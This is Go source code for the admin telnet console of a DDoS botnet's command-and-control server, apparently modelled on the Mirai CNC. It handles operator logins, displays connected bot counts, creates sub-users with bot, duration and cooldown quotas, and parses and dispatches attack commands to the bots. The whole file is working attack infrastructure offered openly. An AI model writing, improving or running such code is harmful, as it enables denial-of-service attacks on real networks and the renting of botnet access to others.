package main

import (
	"bufio"
	"context"
	"errors"
	"fmt"
	"io"
	"net"
	"sort"
	"strconv"
	"strings"
	"sync"
	"time"
)

const (
	minUsernameLen = 1
	maxUsernameLen = 64
	maxPasswordLen = 255
	maxCooldown    = 86400
)

type Admin struct {
	srv    *Server
	conn   net.Conn
	reader *bufio.Reader

	writeMu sync.Mutex
}

func NewAdmin(srv *Server, conn net.Conn, reader io.Reader) *Admin {
	if reader == nil {
		reader = conn
	}
	return &Admin{srv: srv, conn: conn, reader: bufio.NewReaderSize(reader, 4096)}
}

func (a *Admin) write(p []byte) error {
	a.writeMu.Lock()
	defer a.writeMu.Unlock()
	if err := a.conn.SetWriteDeadline(time.Now().Add(a.srv.cfg.WriteTimeout)); err != nil {
		return err
	}
	return writeFull(a.conn, p)
}

func (a *Admin) writeString(s string) error {
	return a.write([]byte(s))
}

// Handle runs the admin telnet session. The prompt strings and command names
// are kept identical to the original CNC so existing tooling keeps working.
func (a *Admin) Handle() {
	defer func() { _ = a.writeString("\033[?1049l") }()
	_ = a.writeString("\033[?1049h")
	_ = a.writeString("\xFF\xFB\x01\xFF\xFB\x03\xFF\xFC\x22")

	header := a.srv.promptText()
	header = strings.ReplaceAll(header, "\r\n", "\n")
	header = strings.ReplaceAll(header, "\n", "\r\n")
	if err := a.writeString(header); err != nil {
		return
	}

	username, err := a.promptLine("\033[34;1mпользователь\033[33;3m: \033[0m", false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return
	}
	password, err := a.promptLine("\033[34;1mпароль\033[33;3m: \033[0m", true, a.srv.cfg.LoginTimeout)
	if err != nil {
		return
	}

	if err := a.writeString("\r\n"); err != nil {
		return
	}
	spinner := []byte{'-', '\\', '|', '/'}
	for i := 0; i < 15; i++ {
		if err := a.writeString("\r\033[37;1mпроверив счета... \033[31m" + string(spinner[i%len(spinner)])); err != nil {
			return
		}
		time.Sleep(300 * time.Millisecond)
	}

	ctx, cancel := context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
	loggedIn, userInfo, loginErr := a.srv.db.TryLogin(ctx, username, password)
	cancel()
	if loginErr != nil {
		a.srv.logger.Printf("admin login database error: %v", loginErr)
	}
	if !loggedIn {
		_ = a.writeString("\r\033[32;1mпроизошла неизвестная ошибка\r\n")
		_ = a.writeString("\033[31mнажмите любую клавишу для выхода. (any key)\033[0m")
		_, _ = a.readByte(5 * time.Second)
		return
	}

	_ = a.writeString("\r\n\033[0m")
	_ = a.writeString("[+] DDOS | Succesfully hijacked connection\r\n")
	time.Sleep(250 * time.Millisecond)
	_ = a.writeString("[+] DDOS | Masking connection from utmp+wtmp...\r\n")
	time.Sleep(500 * time.Millisecond)
	_ = a.writeString("[+] DDOS | Hiding from netstat...\r\n")
	time.Sleep(150 * time.Millisecond)
	_ = a.writeString("[+] DDOS | Removing all traces of LD_PRELOAD...\r\n")
	for i := 0; i < 4; i++ {
		time.Sleep(100 * time.Millisecond)
		_ = a.writeString(fmt.Sprintf("[+] DDOS | Wiping env libc.poison.so.%d\r\n", i+1))
	}
	_ = a.writeString("[+] DDOS | Setting up virtual terminal...\r\n")
	time.Sleep(1 * time.Second)

	// Bot counter in the terminal title; stopped and waited for when Handle
	// returns so the goroutine cannot outlive the connection.
	done := make(chan struct{})
	var statusWG sync.WaitGroup
	statusWG.Add(1)
	go func() {
		defer statusWG.Done()
		ticker := time.NewTicker(time.Second)
		defer ticker.Stop()
		for {
			select {
			case <-done:
				return
			case <-ticker.C:
				botCount := a.srv.clients.Count()
				if userInfo.maxBots != -1 && botCount > userInfo.maxBots {
					botCount = userInfo.maxBots
				}
				if botCount < 0 {
					botCount = 0
				}
				if err := a.writeString(fmt.Sprintf("\033]0;%d Bots Connected | %s\007", botCount, username)); err != nil {
					_ = a.conn.Close()
					return
				}
			}
		}
	}()
	defer func() {
		close(done)
		statusWG.Wait()
	}()

	if err := a.writeString("\033[37;1m[!] Sharing access IS prohibited!\r\n[!] Do NOT share your credentials!\r\n\033[36;1mReady\r\n"); err != nil {
		return
	}

	for {
		if err := a.writeString("\033[32;1m" + username + "@botnet# \033[0m"); err != nil {
			return
		}
		cmd, err := a.ReadLine(false, a.srv.cfg.AdminIdleTimeout)
		if err != nil || cmd == "exit" || cmd == "quit" {
			return
		}
		if cmd == "" {
			continue
		}

		if userInfo.admin == 1 && cmd == "adduser" {
			if !a.handleAddUser() {
				return
			}
			continue
		}
		if userInfo.admin == 1 && cmd == "botcount" {
			dist := a.srv.clients.Distribution()
			keys := make([]string, 0, len(dist))
			for k := range dist {
				keys = append(keys, k)
			}
			sort.Strings(keys)
			for _, k := range keys {
				if err := a.writeString(fmt.Sprintf("\033[36;1m%s:\t%d\033[0m\r\n", k, dist[k])); err != nil {
					return
				}
			}
			continue
		}

		botCount := userInfo.maxBots
		botCategory := ""
		attackCmd := cmd

		if strings.HasPrefix(attackCmd, "-") {
			countSplit := strings.SplitN(attackCmd, " ", 2)
			if len(countSplit) < 2 || strings.TrimSpace(countSplit[1]) == "" {
				_ = a.writeString("\033[31;1mFailed to parse botcount, usage: -<count> <attack>\033[0m\r\n")
				continue
			}
			count, err := strconv.Atoi(countSplit[0][1:])
			if err != nil {
				_ = a.writeString(fmt.Sprintf("\033[31;1mFailed to parse botcount \"%s\"\033[0m\r\n", countSplit[0][1:]))
				continue
			}
			botCount = count
			attackCmd = countSplit[1]
		}
		if userInfo.admin == 1 && strings.HasPrefix(attackCmd, "@") {
			cataSplit := strings.SplitN(attackCmd, " ", 2)
			if len(cataSplit) < 2 || len(cataSplit[0]) < 2 || strings.TrimSpace(cataSplit[1]) == "" {
				_ = a.writeString("\033[31;1mFailed to parse bot category, usage: @<source> <attack>\033[0m\r\n")
				continue
			}
			botCategory = cataSplit[0][1:]
			if len(botCategory) > 255 {
				_ = a.writeString("\033[31;1mBot category is too long\033[0m\r\n")
				continue
			}
			attackCmd = cataSplit[1]
		}

		if err := validateAttackBotCount(a.srv.cfg, userInfo.maxBots, botCount); err != nil {
			_ = a.writeString("\033[31;1m" + err.Error() + "\033[0m\r\n")
			continue
		}

		atk, err := NewAttackWithLimits(attackCmd, userInfo.admin, a.srv.cfg.AttackLimits())
		if err != nil {
			_ = a.writeString("\033[31;1m" + err.Error() + "\033[0m\r\n")
			continue
		}
		buf, err := atk.Build()
		if err != nil {
			_ = a.writeString("\033[31;1m" + err.Error() + "\033[0m\r\n")
			continue
		}

		// The whitelist must be checked before CanLaunchAttack records history,
		// otherwise a blocked attack still consumes the user's cooldown.
		ctx, cancel = context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
		blocked, whitelistErr := a.srv.db.ContainsWhitelistedTargets(ctx, atk)
		cancel()
		if whitelistErr != nil {
			a.srv.logger.Printf("whitelist check failed, blocking attack: %v", whitelistErr)
			_ = a.writeString("\033[31;1mAttack blocked: whitelist check failed\033[0m\r\n")
			continue
		}
		if blocked {
			a.srv.logger.Printf("blocked attack by %s to whitelisted prefix", username)
			_ = a.writeString("\033[31;1mAttack blocked: target overlaps a whitelisted prefix\033[0m\r\n")
			continue
		}

		release, ok := a.srv.gate.Acquire(time.Duration(atk.Duration) * time.Second)
		if !ok {
			_ = a.writeString("\033[31;1mToo many attacks are already running. Try again later.\033[0m\r\n")
			continue
		}
		ctx, cancel = context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
		can, launchErr := a.srv.db.CanLaunchAttack(ctx, username, atk.Duration, attackCmd, botCount, 0)
		cancel()
		if launchErr != nil {
			release()
			_ = a.writeString("\033[31;1m" + launchErr.Error() + "\033[0m\r\n")
			continue
		}
		if !can {
			release()
			_ = a.writeString("\033[31;1mAttack cannot be launched\033[0m\r\n")
			continue
		}
		if err := a.srv.clients.QueueBuf(buf, botCount, botCategory); err != nil {
			release()
			a.srv.logger.Printf("attack queue error: %v", err)
			_ = a.writeString("\033[31;1mAttack could not be dispatched: " + err.Error() + "\033[0m\r\n")
			continue
		}
	}
}

func (a *Admin) promptLine(prompt string, masked bool, timeout time.Duration) (string, error) {
	if err := a.writeString(prompt); err != nil {
		return "", err
	}
	return a.ReadLine(masked, timeout)
}

// readByte reads one byte with a fresh read deadline so idle timeouts are
// measured from the last activity, not from the start of the line.
func (a *Admin) readByte(timeout time.Duration) (byte, error) {
	if err := a.conn.SetReadDeadline(time.Now().Add(timeout)); err != nil {
		return 0, err
	}
	return a.reader.ReadByte()
}

// ReadLine implements the admin line editor, including telnet IAC skipping,
// backspace handling and masked echo. Line length is bounded by maxLineLen.
func (a *Admin) ReadLine(masked bool, timeout time.Duration) (string, error) {
	line := make([]byte, 0, 64)
	for {
		c, err := a.readByte(timeout)
		if err != nil {
			return "", err
		}
		switch c {
		case 0xFF: // telnet IAC: skip command + option
			if _, err := a.readByte(timeout); err != nil {
				return "", err
			}
			if _, err := a.readByte(timeout); err != nil {
				return "", err
			}
		case '\n', 0x00:
			if err := a.writeString("\r\n"); err != nil {
				return "", err
			}
			return string(line), nil
		case '\r', '\t':
			// ignored, as in the original CNC
		case 0x7F, 0x08:
			if len(line) > 0 {
				line = line[:len(line)-1]
				if err := a.writeString("\b \b"); err != nil {
					return "", err
				}
			}
		case 0x03:
			if err := a.writeString("^C\r\n"); err != nil {
				return "", err
			}
			return "", nil
		case 0x1B:
			// Consume an ANSI escape sequence (ESC [ ... final) if present.
			next, err := a.readByte(timeout)
			if err != nil {
				return "", err
			}
			switch {
			case next == '[':
				for {
					b, err := a.readByte(timeout)
					if err != nil {
						return "", err
					}
					if b >= 0x40 && b <= 0x7E {
						break
					}
				}
			case next == '\n' || next == 0x00:
				if err := a.writeString("\r\n"); err != nil {
					return "", err
				}
				return string(line), nil
			}
		default:
			if c < 0x20 {
				continue
			}
			if len(line) >= maxLineLen {
				continue // drop excess input instead of growing without bound
			}
			line = append(line, c)
			if masked {
				err = a.writeString("*")
			} else {
				err = a.write([]byte{c})
			}
			if err != nil {
				return "", err
			}
		}
	}
}

// handleAddUser walks through the adduser prompts. It returns false only when
// the connection failed and the caller should terminate the session.
func (a *Admin) handleAddUser() bool {
	newUsername, err := a.promptLine("Enter new username: ", false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	if err := validateUsername(newUsername); err != nil {
		_ = a.writeString("\033[31;1m" + err.Error() + "\033[0m\r\n")
		return true
	}
	newPassword, err := a.promptLine("Enter new password: ", true, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	if err := validatePassword(newPassword); err != nil {
		_ = a.writeString("\033[31;1m" + err.Error() + "\033[0m\r\n")
		return true
	}
	maxBotsStr, err := a.promptLine("Enter wanted bot count (-1 for full net): ", false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	maxBots, err := strconv.Atoi(strings.TrimSpace(maxBotsStr))
	if err != nil || maxBots < -1 || maxBots > a.srv.cfg.MaxBots {
		_ = a.writeString(fmt.Sprintf("\033[31;1mBot count must be -1 or between 0 and %d\033[0m\r\n", a.srv.cfg.MaxBots))
		return true
	}
	durationStr, err := a.promptLine("Max attack duration (-1 for none): ", false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	duration, err := strconv.Atoi(strings.TrimSpace(durationStr))
	if err != nil || (duration != -1 && (duration < 1 || duration > int(a.srv.cfg.MaxAttackDuration))) {
		_ = a.writeString(fmt.Sprintf("\033[31;1mDuration limit must be -1 or between 1 and %d\033[0m\r\n", a.srv.cfg.MaxAttackDuration))
		return true
	}
	durationLimit := duration
	if duration == -1 {
		durationLimit = 0 // 0 means unlimited in CanLaunchAttack
	}
	cooldownStr, err := a.promptLine("Cooldown time (0 for none): ", false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	cooldown, err := strconv.Atoi(strings.TrimSpace(cooldownStr))
	if err != nil || cooldown < 0 || cooldown > maxCooldown {
		_ = a.writeString(fmt.Sprintf("\033[31;1mCooldown must be between 0 and %d\033[0m\r\n", maxCooldown))
		return true
	}
	confirmPrompt := fmt.Sprintf("New account info: \r\nUsername: %s\r\nPassword: ********\r\nBots: %d\r\nDuration limit: %s\r\nCooldown: %d\r\nContinue? (y/N)",
		newUsername, maxBots, durationText(duration), cooldown)
	if err := a.writeString(confirmPrompt); err != nil {
		return false
	}
	confirm, err := a.ReadLine(false, a.srv.cfg.LoginTimeout)
	if err != nil {
		return false
	}
	if confirm != "y" {
		return true
	}
	ctx, cancel := context.WithTimeout(context.Background(), a.srv.cfg.DBTimeout)
	created, createErr := a.srv.db.CreateUser(ctx, newUsername, newPassword, maxBots, durationLimit, cooldown)
	cancel()
	if createErr != nil {
		a.srv.logger.Printf("create user failed: %v", createErr)
		_ = a.writeString("\033[31;1mFailed to create new user. An unknown error occured.\033[0m\r\n")
		return true
	}
	if !created {
		_ = a.writeString("\033[31;1mFailed to create new user: username already exists.\033[0m\r\n")
		return true
	}
	_ = a.writeString("\033[32;1mUser added successfully.\033[0m\r\n")
	return true
}

func durationText(d int) string {
	if d == -1 {
		return "unlimited (-1)"
	}
	return strconv.Itoa(d) + "s"
}

func validateUsername(name string) error {
	if len(name) < minUsernameLen || len(name) > maxUsernameLen {
		return fmt.Errorf("username must be between %d and %d characters", minUsernameLen, maxUsernameLen)
	}
	for i := 0; i < len(name); i++ {
		c := name[i]
		ok := (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') || (c >= '0' && c <= '9') || c == '_' || c == '-' || c == '.'
		if !ok {
			return errors.New("username may only contain letters, digits, '_', '-' and '.'")
		}
	}
	return nil
}

func validatePassword(password string) error {
	if password == "" || len(password) > maxPasswordLen {
		return fmt.Errorf("password must be between 1 and %d bytes", maxPasswordLen)
	}
	if containsControlChars(password) {
		return errors.New("password must not contain control characters")
	}
	return nil
}

// validateAttackBotCount enforces both the per-user bot allowance and the
// global per-attack cap. -1 means "all bots" and is only allowed for users
// whose own limit is unlimited (-1).
func validateAttackBotCount(cfg *Config, userMax, requested int) error {
	if requested == 0 {
		return errors.New("Bot count must be at least 1, or -1 for all bots")
	}
	if requested < -1 {
		return errors.New("Bot count must be at least 1, or -1 for all bots")
	}
	if requested != -1 && requested > cfg.MaxBotsPerAttack {
		return fmt.Errorf("Bot count to send is bigger than the allowed maximum of %d", cfg.MaxBotsPerAttack)
	}
	if userMax != -1 && (requested == -1 || requested > userMax) {
		return errors.New("Bot count to send is bigger then allowed bot maximum")
	}
	return nil
}
